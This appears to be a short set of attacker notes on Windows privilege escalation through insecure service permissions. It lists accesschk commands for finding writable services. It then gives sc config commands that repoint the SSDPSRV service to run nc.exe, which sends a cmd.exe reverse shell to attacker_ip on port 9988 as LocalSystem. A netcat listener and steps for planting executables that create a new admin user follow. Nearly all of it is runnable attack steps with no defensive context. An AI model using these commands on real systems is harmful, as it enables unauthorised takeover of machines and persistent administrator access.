## Notes
* Use accesschk to check services with RW access
* Either upnphost or SSDPSRV 

## Put accesschk to victim 
* cd C:\Inetpub\wwwroot\winxp

## Check for insecure services
* accesschk users -cw * /accepteula
* accesschk.exe -uwcqv "Authenticated Users" * /accepteula
* accesschk users -cuwcqv * /accepteula

## Change sc to create reverse shell to attacker
* `sc config SSDPSRV binpath= "C:\Inetpub\wwwroot\nc.exe -nv attacker_ip  9988 -e C:\WINDOWS\System32\cmd.exe"`
* `sc config SSDPSRV depend= ""`
* `sc config SSDPSRV obj= ".\LocalSystem" password= ""`
* `sc qc SSDPSRV `
* `sc config SSDPSRV start= auto`
* `net start SSDPSRV `

## Listen on attacker
* nc -nlvp 9988

## Attacker to execute exe to create new admin user
* Create c files to create new admin user
* Convert c files to exe files
* Run the exe files
** C:\Inetpub\wwwroot\addnewuser.exe
** C:\Inetpub\wwwroot\addusertoAdmin.exe